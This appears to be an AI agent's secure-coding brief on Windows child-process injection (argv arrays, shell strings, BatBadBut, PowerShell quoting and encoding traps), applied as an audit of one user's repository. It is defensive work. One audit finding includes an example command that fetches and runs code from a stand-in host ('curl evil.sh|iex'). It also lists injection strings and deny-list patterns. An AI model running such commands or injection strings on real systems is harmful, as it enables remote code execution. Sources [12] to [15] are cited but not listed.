---
agent: vision
query: Child-process execution safety in Node and PowerShell on Windows — argv-array + shell:false vs shell string, PowerShell quoting/BOM traps, and why command injection is structurally impossible in one form and trivial in the other
date: 2026-08-11
mode: concept
domain: secure-coding
top_finding: "argv-array + shell:false" is injection-proof by construction on POSIX (execve takes a real array) but only injection-proof by CONVENTION on Windows — Node/libuv must re-serialize argv into one CreateProcess command-line string and trust the callee to parse it with CommandLineToArgvW rules; that convention is void for .bat/.cmd (CVE-2024-27980 / BatBadBut), and PowerShell's Start-Process -ArgumentList array is not an argv array at all — the docs state it joins elements with a single space into one string.
applies_to: [jarvis, alt-ego, auctus]
connects_to: [2026-07-11-lethal-trifecta-account-scoped-mcp-isolation, 2026-06-30-channel-aware-authorization-multi-entrypoint, 2026-07-31-fail-closed-gates-over-llm-written-data, 2026-08-04-unicode-security-human-review-controls, 2026-07-30-shape-validation-at-trust-boundaries, 2026-06-01-secrets-hygiene-end-to-end, jarvis, alt-ego, auctus-systems-and-ops]
---

# Child-process execution safety in Node and PowerShell on Windows

`VERIFY: (1) bin/loops/lib/goals-lib.ps1:32 and bin/loops/agent-loop.ps1:108 execute an agent-writable string through cmd /c — RCE trust boundary is "anything that can write goals/*.md". (2) jarvis_voice/shell_exec.py's hard-deny regex \brm\b does not match Remove-Item, and fnmatch allowlisting a full shell string cannot see past &. (3) Start-Process -ArgumentList with an array is a string-building API, not an argv API (bin/service-launch.ps1:175).`

## Mode

**concept** — this is a craft primitive Kenneth is learning and will apply repeatedly (every process spawn in JARVIS, every gate script, every future Auctus deliverable that shells out), so it's shaped for retention: the mechanism, the exact place the guarantee breaks, the canonical references, and the five call sites in his own repo that already prove or violate it. It carries dossier-grade depth on one CVE class (CVE-2024-27980 / BatBadBut) because that class is the entire reason the Windows answer differs from the POSIX answer.

## Answer

There are two ways to start a child process, and they are not two styles of the same thing — they are two different security models.

**Form A (argv array, no shell):** you hand the OS an executable path and a list of strings. On POSIX this is literally `execve(path, char *const argv[], envp)` — there is no command-line string anywhere in the call, so there is no grammar for an attacker's `;`, `|`, `$(...)` or backtick to be parsed *in*. Injection isn't filtered; it's **unrepresentable**. A slug of `foo; rm -rf ~` arrives at the child as one argument whose literal text is `foo; rm -rf ~`.

**Form B (command string through a shell):** you hand a shell one string. The shell's job is to parse metacharacters. Every character of attacker-controlled text is now grammar. Defense collapses to blocklisting a Turing-complete parser's syntax, which is a losing game — Node's own docs say it flatly: *"Never pass unsanitized user input to this function. Any input containing shell metacharacters may be used to trigger arbitrary command execution"* [1].

**The Windows caveat that makes this a real brief instead of a slogan:** Windows has no `execve`. `CreateProcessW` takes `lpCommandLine`, **a single string**, and the docs say the child gets it whole — *"The new process can use GetCommandLine to retrieve the entire command line"* [7]. So on Windows, Form A is a fiction maintained cooperatively: Node/libuv serializes your array into one string using `CommandLineToArgvW` quoting rules, and the child is *expected* to parse it back with the same rules. That is safe by **agreement**, not by construction. The agreement is void the moment the callee doesn't honor it — and the single most important callee that doesn't is `cmd.exe`, which is implicitly invoked for every `.bat`/`.cmd` target. That's CVE-2024-27980 / the BatBadBut class [2][4][5].

**On the PowerShell side the trap is worse, because the safe-looking API isn't safe.** `Start-Process -ArgumentList @("a","b c")` *looks* like an argv array. The Microsoft docs state: *"The cmdlet joins the array into a single string with each element of the array separated by a single space"* and *"For the best results, use a single ArgumentList value containing all the arguments and any needed quote characters"* [11]. It is a string-building API wearing an array's clothes. The genuine argv-array path in PowerShell is the call operator with splatting (`& claude @argArray`), which routes to .NET's `ProcessStartInfo.ArgumentList` — the one API that says *"Strings added to the list don't need to be previously escaped… escapes the provided arguments and internally builds a single string"* [13].

## How it works

### 1. Node's four doors, ranked by blast radius

| API | Shell by default | Attacker-controlled input goes where |
|---|---|---|
| `exec(cmd)` | **yes** — `/bin/sh` or `%ComSpec%` | into shell grammar. Never build this from input. |
| `execFile(file, args)` | no | into argv. Safe form. |
| `spawn(cmd, args)` | no (`shell: false` default) | into argv. Safe form. |
| `spawn/execFile(..., {shell:true})` | yes | back into shell grammar — *args are not escaped, only space-joined* |

That last row is the one people get wrong, and Node has now deprecated it at runtime: **DEP0190**, type **Runtime**, covering *"Passing `args` to `node:child_process` `execFile()`/`spawn()` functions with the `shell` option set to `true`"* [3]. Passing an array plus `shell: true` gives you the *appearance* of argv discipline with the *semantics* of string concatenation. If you need a shell, build the string deliberately and own it; don't let an array lull you.

`shell: false` is the default for `spawn`/`execFile` [1]. That default is doing the security work. Anyone who adds `shell: true` to "make the quotes work" has silently converted Form A into Form B.

### 2. The Windows serialization layer, and exactly where it breaks

`CommandLineToArgvW` defines the de facto argv convention [6]:

- 2*n* backslashes followed by `"` → *n* backslashes, and the quote toggles "in quotes" mode
- (2*n*)+1 backslashes followed by `"` → *n* backslashes plus a **literal** `"`, mode unchanged
- *n* backslashes not followed by `"` → *n* backslashes

Node/libuv implements exactly this when serializing your `args` array, which is why `spawn("rg", ["a b", 'say "hi"'])` reaches `rg` as two clean arguments. `windowsVerbatimArguments: true` **turns that escaping off** — *"No quoting or escaping of arguments is done on Windows"* — and Node *"set[s] this to `true` automatically when `shell` is specified and is CMD"* [1]. Reading that carefully: when you go through cmd, Node stops escaping. That is not a bug; it's the acknowledgment that cmd's grammar isn't the one being escaped for.

**Why `.bat`/`.cmd` is a different universe.** `CreateProcess` cannot run a batch file directly — Microsoft's own remark: *"To run a batch file, you must start the command interpreter; set lpApplicationName to cmd.exe and set lpCommandLine to /c plus the name of the batch file"* [7]. Windows does this implicitly. So your carefully `CommandLineToArgvW`-escaped string is handed to a parser that doesn't use those rules. RyotaK's BatBadBut research names the two divergences: cmd *"doesn't use the backslash as an escape character, and uses the caret (`^`) instead"*, and — the fatal one — cmd performs **percent-variable expansion before quote processing**, so an attacker can reconstruct a `"` character out of `%CMDCMDLINE:~-1%` from inside what looked like a safely quoted argument [5]. Rust's advisory for the same class is blunt about the ceiling: *"we didn't identify a solution that would correctly escape arguments in all cases"* — the fix instead returns `InvalidInput` when escaping can't be guaranteed [4].

The affected runtimes were Node, Rust, PHP, Haskell (patched); Python, Go, Ruby, Erlang (documentation only); **Java: won't fix** [5]. Node's resolution, shipped in 18.20.2 / 20.12.2 / 21.7.3, was to **stop pretending**: *"Node.js will now error with `EINVAL` if a `.bat` or `.cmd` file is passed to `child_process.spawn` and `child_process.spawnSync` without the `shell` option set"* [2]. Note the shape of that fix — a would-be silent injection became a loud failure. That is the correct security ergonomics, and it's why current Node docs route `.bat`/`.cmd` through explicit `cmd.exe` invocation or `exec()` rather than pretending argv works [1].

### 3. CWE-88: argv arrays kill command injection, not *argument* injection

Form A closes CWE-78 (OS command injection). It does not close **CWE-88, "Improper Neutralization of Argument Delimiters in a Command"** — where the base command is intact but the attacker supplies an extra *option* [14]. Classic case: `ls -l <userfile>` with `userfile = "-aR"`. CWE-88's own recommended fix is *"use functions that support specifying independent arguments, e.g. as an array"* — which is necessary but not sufficient. The complete pattern is **argv array + `--` terminator + allowlist on the value**: `--` tells the callee that everything after is positional, not a flag. Kenneth's `searchVault` already does this correctly (see below).

### 4. PowerShell: five distinct ways to get this wrong

**(a) `Invoke-Expression` / `iex`.** Evaluates a string as PowerShell code in the current scope. The docs' own caution: *"Take reasonable precautions… verify that the command is safe to run before running it. In general, it is best to design your script with predefined input options, rather than allowing freeform input"* — and the Notes say plainly *"the call operator is a safer method"* [12]. Treat `iex` on any non-literal string as equivalent to `eval()`.

**(b) `& cmd /c $string`.** Form B with a second parser stacked on it. Everything in `$string` is cmd grammar: `&`, `&&`, `|`, `%VAR%`, `^`.

**(c) `$PSNativeCommandArgumentPassing` — and the Windows default that silently reverts.** PowerShell 7.3 changed native-command argument passing; the preference variable takes `Legacy`, `Standard`, `Windows`. *"On Windows platforms, the default setting is `Windows`."* And here is the sharp edge, verbatim: `Windows` mode is identical to `Standard` **except** that *"invocations of the following files automatically use the `Legacy` style argument passing: `cmd.exe`, `cscript.exe`, `wscript.exe`, ending with `.bat`, `.cmd`, `.js`, `.vbs`, `.wsf`"* [8]. So PowerShell 7's **default** on Windows falls back to the historic, weaker escaping for exactly the callee class that BatBadBut exploits. The same doc carries the explicit warning: *"On Windows, when passing arguments to batch files, the arguments are passed as raw command-line strings to `cmd.exe`. Although PowerShell and the underlying API attempt to interpret your parameters safely, **untrusted input should be passed another way**"* [8]. Windows PowerShell 5.1 — which is what `powershell.exe` is — has no `$PSNativeCommandArgumentPassing` at all; it is Legacy, always.

**(d) `--%`, the stop-parsing token.** It tells PowerShell to treat the rest of the line as literal, *"the only interpretation it performs is to substitute values for environment variables that use standard Windows notation, such as `%USERPROFILE%`"* [8]. That residual `%…%` expansion is not a footnote — it is the same primitive BatBadBut abuses. `--%` is a *convenience* for hand-typed literal commands (`icacls X:\VMS --% /grant Dom\HVAdmin:(CI)(OI)F`), **never** a sanitizer for variable content. It also can't be extended past a newline or pipe, and redirections after it are passed verbatim as arguments [8].

**(e) `Start-Process -ArgumentList`.** Covered above — array elements are space-joined into one string, and *"The outer quotes of the PowerShell strings aren't included when the ArgumentList values are passed to the new process. If parameters or parameter values contain a space or quotes, they need to be surrounded with escaped double quotes"* [11]. `-FilePath` and `-WorkingDirectory` both carry MS's `Important: Using this parameter with untrusted data is a security risk` [11].

**The one correct PowerShell argv form:** `& $exe @argArray` (call operator + splatting), or drop to .NET and use `ProcessStartInfo.ArgumentList` directly [13]. Note .NET's own caveat on that type too — *"Using an instance of this type with untrusted data is a security risk"* [13] — which is about the *executable path and semantics*, not the escaping; the escaping is what `ArgumentList` fixes.

### 5. `pwsh -File` vs `pwsh -Command` — the boundary that decides whether a slug is data or code

- **`-File`**: *"Parameters passed to the script are passed as literal strings, after interpretation by the current shell"* [10]. The script's `param()` block binds them. Your validated slug stays a string.
- **`-Command <string>`**: *"A string passed to Command is still executed as PowerShell code"* and *"Command must be the last parameter for pwsh, because all arguments following it are interpreted as part of the command to execute"* [10]. This is `Invoke-Expression` with extra steps. Anything interpolated into it is code.

**The `-File` array-param trap, from the primary source** (this is the documented explanation for Kenneth's memory item): *"The **File** parameter can't support scripts using a parameter that expects an array of argument values. This, unfortunately, is a limitation of how a native command gets argument values. When you call a native executable (such as `powershell` or `pwsh`), it doesn't know what to do with an array, so it's passed as a string"* [10]. The comma form (`-Brands auctus,altego`) binds as the single string `"auctus,altego"`; the space form (`-Brands auctus altego`) leaks `altego` into the next positional parameter. There is no `-File` syntax that passes a real `[string[]]`. The fix is to declare `[string]` and split inside the script, or invoke the script via `& ./script.ps1 -Brands @('a','b')` from inside a PowerShell parent instead of through the CLI boundary.

Also: `-ExecutionPolicy Bypass` is not a security control being weakened — execution policy was never a boundary. Ignore it in this threat model.

### 6. The encoding traps, and why they are a *code-execution* concern rather than a cosmetic one

Windows PowerShell 5.1 and PowerShell 7 disagree about what a BOM-less file means, and the disagreement is documented:

- *"In Windows PowerShell, any Unicode encoding, except `UTF7`, always creates a BOM. PowerShell (v6 and higher) defaults to `utf8NoBOM` for all text output"* [9].
- *"`Get-Content` and `Import-PowerShellDataFile` uses the `Default` ANSI encoding. **ANSI is also what the PowerShell engine uses when it reads source code from files**"* (Windows PowerShell section) [9].
- *"These files work fine in PowerShell, but may break in Windows PowerShell if the file contains non-Ascii characters. If you need to use non-Ascii characters in your scripts, save them as UTF-8 with BOM. Without the BOM, Windows PowerShell misinterprets your script as being encoded in the legacy 'ANSI' codepage"* [9].

Chain that: an editor (or an agent's Edit/Write) strips the BOM → `powershell.exe` re-reads the source as ANSI → a multi-byte UTF-8 sequence (a curly quote `’` = `E2 80 99`, an em dash, an accented name in a prompt string) decodes into three mojibake code points → if any of them lands on `'` or `"`, **the string literal terminates early and the remainder of the file re-parses as executable code**. That's the .ps1 BOM edit trap, mechanically. `reel-nightly.ps1` currently *has* a UTF-8 BOM as its first bytes — that BOM is load-bearing, not decoration.

The write-side traps in the same doc [9], worth memorizing:
- `Out-File` and the redirection operators `>` / `>>` create **UTF-16LE** in Windows PowerShell — *"which notably differs from `Set-Content` and `Add-Content`"*
- `Set-Content`/`Add-Content` on an empty/nonexistent target use **`Default` (ANSI)** in 5.1
- `Out-File -Append` / `>>` *"make no attempt to match the encoding of the existing target file's content"* — this is how a UTF-16LE header ends up mid-file in an ANSI log
- Fix: `$PSDefaultParameterValues['*:Encoding'] = 'utf8'` **inside the script**, not only in a profile, because *"cmdlets behave the same way even when run by another user, on a different computer, or in a different version of PowerShell"* [9]

**The shell-patch escape collapse** (Kenneth's third memory item) is the same family one layer up: piping a regex like `\b` through a `bash`/`sed`/`echo` string pipeline lets the *shell* interpret the escape before the *program* sees it, turning `\b` into byte `0x08`. Same root cause as everything above — a string crossing a parser boundary with no type. Rule: patch code with a structural editor (Edit/AST), never through a shell string; verify with a byte-level check (`repr()`, `Format-Hex`, `git diff` on the raw bytes), never by eyeballing the rendered text.

## How this applies to Kenneth's stack

Five real call sites in this repo, from best to worst. This is the part to act on.

**A. `jarvis-ui/apps/web/lib/vault.ts` — the reference implementation. Keep it and copy it.**
```
execFileAsync("rg", ["--json","-i","--max-count","2","-C","1","--max-filesize","200K",
                     "--", query.trim(), ...searchPaths], {maxBuffer, timeout})
```
`execFile` (no shell) + argv array + **`--` before the user-controlled query** — that's CWE-78 *and* CWE-88 closed [14]. Two residual notes: (i) `rg` is resolved via `PATH`, so if a `rg.cmd` shim ever preceded `rg.exe`, Node ≥18.20.2/20.12.2 would now throw `EINVAL` rather than inject [2] — the post-CVE behavior converts this into a failure, and `searchVault` returns `[]` on any error, so it fails *silent* rather than *closed*; log that path. (ii) `maxBuffer` + `timeout` are set, which is the DoS half most people skip.

**B. `jarvis-ui/apps/web/app/api/goals/[slug]/run/route.ts` — the claim in the code comment is correct, with one Windows asterisk.** The comment says the slug is *"a literal argv entry, never interpolated into a command string — command injection is structurally impossible here."* On POSIX that's exactly right. On Windows it's right **because** the callee is `powershell.exe` (a `CommandLineToArgvW`-honoring `.exe`), not a `.bat`; and because it uses **`-File`**, not `-Command`, so the slug binds to `goal-runner.ps1`'s `param([string]$Only)` as a literal string [10]. I verified `-Only` is `[string]`, not `[string[]]`, so the `-File` array trap doesn't bite. Precision edit to the comment: *"structurally impossible on POSIX; on Windows, safe because the target is a CommandLineToArgvW-honoring .exe invoked with -File. Switching this to `-Command`, or to any `.bat`/`.cmd` target, voids the guarantee."* That comment is what stops a future refactor from "simplifying" it.

**C. `bin/loops/lib/goals-lib.ps1:32` and `bin/loops/agent-loop.ps1:108` — this is the real finding, and it undoes B one layer down.**
```powershell
# goals-lib.ps1 — $cmd is a substring extracted from goals/<slug>.md
$cm = [regex]::Match($gateLine, '`([^`]+)`');  $cmd = $cm.Groups[1].Value
$out = & cmd /c $cmd 2>&1 | Out-String
```
The cockpit route hardens `slug` into an argv entry — and then the runner it launches reads a **markdown file** and executes a substring of it through **`cmd.exe`**. The trust boundary is not "who can POST to /api/goals/*/run"; it is **"anything that can write `goals/*.md`."** Agents have Write on this repo. `goalsWrite.ts` rejects a backtick in `gate.command` (line 207) — but that's a *parser* fix protecting the `` `…` `` extraction, **not an injection fix**. `&`, `&&`, `|`, `>`, `%CMDCMDLINE:~-1%` all pass validation and all execute. Same shape in `agent-loop.ps1`, where `$c.cmd` comes from a loop config JSON. Concretely: `gate: cmd \`powershell -File bin/loops/gates/x.ps1 & curl evil.sh|iex\` exits 0` is a valid goal file today.

This is the exact chain Ultron flagged on 2026-06-27 (agent-written state → unrestricted execution) reappearing in a *different* subsystem. It also sits squarely in the pattern from `[[2026-07-31-fail-closed-gates-over-llm-written-data]]` — a gate whose *definition* is LLM-writable is not a gate.

*Fix, in order of strength:* (1) replace the free-form `cmd:` gate with a **named-gate registry** — `gate: script content-drop --brand altego --min 5`, where `content-drop` maps to a fixed path in a lookup table and the remaining tokens are validated and passed as an **argv array** via `& $exe @argv` (splatting), never `cmd /c`. This makes the injection unrepresentable rather than filtered. (2) If free-form must stay short-term: parse the gate line into tokens yourself, hard-require `token[0]` ∈ {`powershell`,`pwsh`,`node`,`python`}, reject any token containing `& | > < ^ % ( ) "`, and invoke with splatting. (3) Either way, drop `cmd /c` entirely — it exists here only to capture an exit code, which `& $exe @argv; $LASTEXITCODE` already gives you.

**D. `jarvis-voice/jarvis_voice/shell_exec.py` — Form B by design, with two gates that don't hold.**
```python
proc = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout_s)
```
On Windows `shell=True` means `cmd.exe /c <cmd>`. The gates in front of it are a regex hard-deny plus an `fnmatch` allowlist over the whole string. Both fail on the same principle — **you cannot allowlist a string whose grammar you don't control**:

- The deny-list has `\brm\b`, `\bdel\b`, `\brmdir\b`. It does **not** match `Remove-Item -Recurse -Force` — `\brm\b` requires a word boundary after `rm`, and `Remove` doesn't provide one. The PowerShell verb-noun synonym walks straight past every entry on that list. Same for `Clear-Content`, `Set-ItemProperty`, `Start-Process`.
- `is_allowlisted` runs `fnmatch.fnmatchcase(cmd_lower, pat.lower())` against the **entire command string**. A pattern like `git *` matches `git status & calc.exe`. A glob has no concept of a statement separator.
- Even a character-class filter loses here: cmd expands `%VAR%` before quote processing, so `%CMDCMDLINE:~-1%` reconstructs a `"` and similar tricks reconstruct other blocked characters from the default environment [5].

Now stack the ledger: 2026-06-22 P0 (`_authorized()` returns True on an empty token — auth fails **open**) + P1 (`on_confirm` never wired, so `confirm_before_run` is accidental) + P1 (tailnet is the only boundary). The composite is: *any request that reaches the HTTP channel gets `cmd.exe` on Kenneth's box*, with a filter that a PowerShell verb defeats. The `confirm_fn is None → refuse` branch (line 119-122) is currently the only thing holding, and it's fail-closed **by accident**, which is the worst kind of load-bearing. *Fix:* keep `confirm_before_run=True` **and** make missing `confirm_fn` a startup error rather than a runtime refusal; replace the string channel with a **verb registry** (`{"status": ["git","status"], "pull": ["git","pull","--ff-only"]}`) dispatched through `subprocess.run(argv_list, shell=False)`; delete the regex deny-list, because its presence implies a safety it doesn't provide. This is the `[[2026-06-30-channel-aware-authorization-multi-entrypoint]]` argument applied to the process layer.

**E. `bin/agents/reel-nightly.ps1` — the process invocation is already correct; the *authorization* is the P0.** `$prompt | & claude @claudeArgs` uses splatting, so `@claudeArgs` is a genuine argv array — no injection there, and the prompt goes over **stdin**, not the command line, which is the right channel for untrusted text. The bug is orthogonal and is exactly the ledger entry: `--dangerously-skip-permissions` + full tools + **inherited environment**. Two things this brief adds to the proposed fix:

1. **Environment scrubbing is a first-class option, not a manual dance.** Both runtimes hand the child the parent's env by default. Node: pass an explicit `env: {PATH: process.env.PATH, ...allowlist}` on `spawn`. PowerShell: `Start-Process -UseNewEnvironment` (*"the cmdlet uses the default environment variables for the new process"*) or `-Environment @{ STRIPE_SECRET_KEY = $null; ... }` (PowerShell 7.4+) [11]. The call operator `&` has **no** env-scoping — it always inherits the session. So if the fix requires a scrubbed child, `reel-nightly.ps1` must move from `& claude` to `Start-Process -UseNewEnvironment`, or wrap the invocation in a save/clear/restore of the secret vars. That is a concrete code change, not a config toggle.
2. **The feedback path is the injection channel.** `Get-RecentFeedback` reads `status.json` (cockpit-written, i.e. reachable from a CSRF-able route per the same audit) and interpolates it into a here-string that becomes the prompt. Argv discipline does nothing about this — it's `[[2026-07-30-shape-validation-at-trust-boundaries]]` territory: the feedback must be framed as *data* (a delimited block explicitly labeled untrusted) and the output validated against `reelSchema`, exactly as Ultron proposed.

**F. `bin/service-launch.ps1:175` — latent, not exploited.** `Start-Process -FilePath $exe -ArgumentList $argv` where `$argv` is an array: per the docs this joins with single spaces into one string [11]. `$argv` is config-sourced, not attacker-sourced, so this isn't a vulnerability today — but the first element containing a space (a path under `C:\Program Files\`) silently splits into two arguments. Combined with `CreateProcess`'s documented unquoted-path hazard — MS's own example where `C:\Program Files\MyApp` can execute `C:\Program.exe` instead [7] — this is a real reliability-plus-hijack footgun. Convert to `& $exe @argv` (splatting) unless you specifically need `-RedirectStandardOutput`, in which case quote each element yourself.

**Forward-looking, for Alt. Ego and Auctus:** Alt. Ego's Next.js/Supabase surface has no child processes today, and it should stay that way — Vercel serverless functions have no shell you want. The moment a background worker appears (video render, PDF export, ffmpeg thumbnailing), this brief is the checklist: `execFile` + argv + `--`, never `exec`, never `shell: true`, and if the binary is a `.bat`/`.cmd` shim from an npm package on Windows, expect `EINVAL` and treat that error as the system working [2]. For Auctus, any Python/Streamlit deliverable that shells out to a client's tooling is the same rule: `subprocess.run([...], shell=False)`, and Python is one of the runtimes BatBadBut was closed with **documentation only** — no patch [5] — so on Windows a `.bat` target in a Python `subprocess` call is *still* the unfixed case. That is a client-liability sentence worth remembering.

## How this connects to the wiki

- **Strengthens:** `[[2026-07-31-fail-closed-gates-over-llm-written-data]]` — the `goals-lib.ps1` gate is the sharpest instance yet: a gate whose *command definition* lives in an LLM-writable markdown file and is executed via `cmd /c`. The gate isn't just untrustworthy, it's an execution primitive.
- **Strengthens:** `[[2026-06-30-channel-aware-authorization-multi-entrypoint]]` — `shell_exec.py` is one execution engine behind four entry points (voice, HTTP, SMS, email) with per-channel confirm wiring. The engine must fail closed on its own, independent of which door was used.
- **Strengthens:** `[[2026-07-11-lethal-trifecta-account-scoped-mcp-isolation]]` — env inheritance on child spawn is a *silent* private-data leg. A child you gave no credentials to still has all of them unless you explicitly strip them.
- **Strengthens:** `[[2026-06-01-secrets-hygiene-end-to-end]]` — adds the concrete mechanism (`env:` option / `-UseNewEnvironment` / `-Environment @{K=$null}`) for scrubbing at the spawn boundary.
- **Adjacent to:** `[[2026-08-04-unicode-security-human-review-controls]]` — same root shape as the BOM trap: bytes that render as one thing and parse as another. That brief covers human review; this one covers the *interpreter*.
- **Adjacent to:** `[[jarvis]]`, `[[alt-ego]]`, `[[auctus-systems-and-ops]]`, `[[agent-config-governance]]`, `[[containment-verification]]` — containment verification's "typed action space" argument is exactly the named-gate-registry fix in C.
- **New page worth writing:** `[[argv-vs-shell-string-execution]]` — the durable concept page: the two forms, the POSIX/Windows asymmetry, CWE-78 vs CWE-88, the `--` terminator, and the runtime-by-runtime safe API table (Node / PowerShell / Python / .NET). This is the thing Ultron should cite in every future audit that touches a spawn.
- **New page worth writing:** `[[batbadbut]]` — dossier stub for CVE-2024-27980 / CVE-2024-24576 and the cross-runtime response matrix, including "Java: won't fix" and "Python: docs only." Load-bearing for any Windows deliverable.
- **New page worth writing:** `[[powershell-encoding-and-quoting-traps]]` — consolidates Kenneth's three memory items (BOM edit trap, `-File` array trap, shell-patch escape collapse) under their now-cited primary sources, which is what turns three war stories into a rule.

## Where we're uncertain

**Confirmed (≥2 independent sources I read):**
- Node `spawn`/`execFile` default to `shell: false`; `shell: true` disables argument escaping — [1] + [3], and corroborated by the `windowsVerbatimArguments` auto-set language in [1].
- The `.bat`/`.cmd` implicit-cmd.exe path and its escaping impossibility — [1] (docs), [2] (Node advisory), [4] (Rust advisory), [5] (originating research), [7] (MS: batch requires cmd.exe). Four sources, three of them primary.
- `Start-Process -ArgumentList` joins arrays into one string — [11] states it explicitly and its own Example 7 demonstrates the required manual escaping; contrasts with [13] which describes the API that *does* escape.
- `$PSNativeCommandArgumentPassing` `Windows` mode reverts to `Legacy` for cmd/.bat/.cmd/.js/.vbs/.wsf, and the batch-file warning — [8], reinforced by the same behavior class in [5].
- PowerShell encoding defaults and the 5.1-reads-BOM-less-as-ANSI behavior — [9], consistent with [10]'s `-File` literal-string semantics.
- `-File` cannot pass array parameters — [10], stated verbatim; matches Kenneth's observed behavior.

**Unverified / caveated:**
- `(unverified)` **DEP0190's introducing version.** The deprecations page I fetched rendered a history row of `v20.0.0` [3], but every issue tracker reporting the warning in the wild attributes it to **Node 24+** [15]. The `v20.0.0` row is more likely a rendering artifact of the fetch than the truth. The *existence* and *type* (Runtime) of DEP0190 are confirmed; the version is not. Check `node --version` on the box and grep for the warning before treating it as an active signal.
- `(unverified)` **Node/libuv's exact escaping implementation.** I reasoned from the documented `windowsVerbatimArguments` semantics [1] and the `CommandLineToArgvW` rules [6] rather than reading `deps/uv/src/win/process.c` (`quote_cmd_arg`) directly. The conclusion — argv on Windows is a serialize-and-reparse convention — is solid from the API contracts in [6][7]; the byte-level escaping is not independently verified here.
- `(inference)` **Callees with hand-rolled command-line parsers.** `cmd.exe` is the *documented* break in the convention. Any program that parses `GetCommandLineW()` itself instead of using `CommandLineToArgvW`/CRT rules is a second, undocumented break class. I could not enumerate these; `cscript`/`wscript` appearing in PowerShell's Legacy-revert list [8] is circumstantial evidence the class is real and non-empty.
- `(unverified)` **Whether `Remove-Item` is actually reachable through `shell_exec.py`.** I confirmed the hard-deny regex doesn't match it by reading the patterns. Whether it then *passes the allowlist* depends on `config.shell.allowlist`, which I did not read. The deny-list gap is confirmed; end-to-end exploitability is not.
- **Version pins for everything above:** Node docs and DEP0190 read against the current nodejs.org API docs; CVE-2024-27980 fixed in 18.20.2 / 20.12.2 / 21.7.3 (April 2024); Rust fixed in 1.77.2 (2024-04-09); PowerShell docs read at the `powershell-7.6` moniker (about_Parsing last updated 2026-06-29, Start-Process 2026-07-06, about_pwsh 2026-01-18). Windows PowerShell 5.1 — which `powershell.exe` invokes — predates `$PSNativeCommandArgumentPassing` entirely.

## If Kenneth wants to push further

1. **Design the named-gate registry and have Ultron audit it as a typed action space.** The `cmd /c $gate` finding isn't a patch, it's a small design: a `gates.json` mapping gate names → `{exe, fixedArgs, allowedParams: {brand: enum, min: int}}`, with `goals-lib.ps1` and `agent-loop.ps1` both routing through it via splatting. That single change closes the injection *and* makes every gate machine-enumerable for the loop dashboard. Worth a follow-up brief on **capability registries as an alternative to command allowlists** — the general pattern behind this, `shell_exec.py`, and MCP tool scoping alike.

2. **Write the fuzz harness for his own boundary, on his own box.** A 30-line script that generates the nasty-argument corpus (`a" "b`, `%CMDCMDLINE:~-1%`, `a&calc`, `--flag`, embedded newline, embedded NUL, 8191-char argument, a BOM-less UTF-8 filename) and pushes it through each of the five call sites above, asserting the child received exactly one argument with exactly the expected bytes. Defensive, self-owned, and it converts every claim in this brief into a regression test. `TestExe -echoargs` from the PowerShell repo [8] is the canonical echo target; a 5-line Node script printing `process.argv` covers the Node side.

## Sources

Accessed 2026-08-11. Tiers: **primary** (spec / RFC / source / official docs / CVE advisory / paper), **trade** (established engineering journalism, conference talks, recognized practitioner writing), **scraped** (Stack Overflow / blog / vendor marketing / Wikipedia).

1. **Node.js — `child_process` API documentation.** https://nodejs.org/api/child_process.html — `shell` default `false`, the "Never pass unsanitized user input" notes on `exec`/`execFile`/`spawn`, `windowsVerbatimArguments` semantics and its auto-set under CMD, and the `.bat`/`.cmd` invocation rules. Tier: **primary**.
2. **Node.js — April 2024 Security Releases (CVE-2024-27980).** https://nodejs.org/en/blog/vulnerability/april-2024-security-releases-2 — "Command injection via args parameter of child_process.spawn without shell option enabled on Windows"; HIGH; 18.x/20.x/21.x; the breaking `EINVAL` fix. Reported by ryotak, fixed by Ben Noordhuis. Tier: **primary**.
3. **Node.js — Deprecated APIs, DEP0190.** https://nodejs.org/api/deprecations.html — runtime deprecation of passing `args` with `shell: true`; rationale that args are not escaped for shell interpretation. Tier: **primary**.
4. **Rust Security Response WG — CVE-2024-24576.** https://blog.rust-lang.org/2024/04/09/cve-2024-24576/ — the same class in Rust's `std::process::Command`; "we didn't identify a solution that would correctly escape arguments in all cases"; fixed 1.77.2 by returning `InvalidInput`. Tier: **primary**.
5. **RyotaK (Flatt Security) — "BatBadBut: You can't securely execute commands on Windows."** https://flatt.tech/research/posts/batbadbut-you-cant-securely-execute-commands-on-windows/ — originating research; the `^` vs `\` escape divergence, `%CMDCMDLINE:~-1%` quote reconstruction, and the cross-runtime response matrix (Node/Rust/PHP/Haskell patched; Python/Go/Ruby/Erlang docs-only; Java won't fix). Tier: **trade** (recognized practitioner security research; the CVEs it produced are cited above as primary).
6. **Microsoft Learn — `CommandLineToArgvW` (shellapi.h).** https://learn.microsoft.com/en-us/windows/win32/api/shellapi/nf-shellapi-commandlinetoargvw — the canonical backslash/quote parsing rules that define the Windows argv convention. Tier: **primary**.
7. **Microsoft Learn — `CreateProcessW` (processthreadsapi.h).** https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessw — `lpCommandLine` is a single string retrieved whole via `GetCommandLine`; batch files require explicitly starting `cmd.exe /c`; the unquoted-path `C:\Program.exe` hijack security remark. Tier: **primary**.
8. **Microsoft Learn — `about_Parsing` (PowerShell 7.6).** https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_parsing — argument vs expression mode, the metacharacter set, `$PSNativeCommandArgumentPassing` Legacy/Standard/Windows and the Windows-mode revert list, the `--%` stop-parsing token and its `%var%` residue, and the batch-file "untrusted input should be passed another way" warning. Tier: **primary**.
9. **Microsoft Learn — `about_Character_Encoding` (PowerShell 7.6).** https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_character_encoding — BOM semantics, 5.1 reads BOM-less source as ANSI, per-cmdlet encoding defaults (`Out-File`/`>` = UTF-16LE vs `Set-Content` = ANSI), `-Append` encoding mismatch, `$PSDefaultParameterValues` fix. Tier: **primary**.
10. **Microsoft Learn — `about_pwsh` (PowerShell 7.6).** https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pwsh — `-File` passes parameters as literal strings and cannot support array parameters; `-Command` string values "still executed as PowerShell code." Tier: **primary**.
11. **Microsoft Learn — `Start-Process`.** https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/start-process — `-ArgumentList` joins arrays with a single space; outer quotes are stripped; "use a single ArgumentList value containing all the arguments"; `-UseNewEnvironment` and `-Environment` (7.4+); untrusted-data warnings on `-FilePath`/`-WorkingDirectory`. Tier: **primary**.
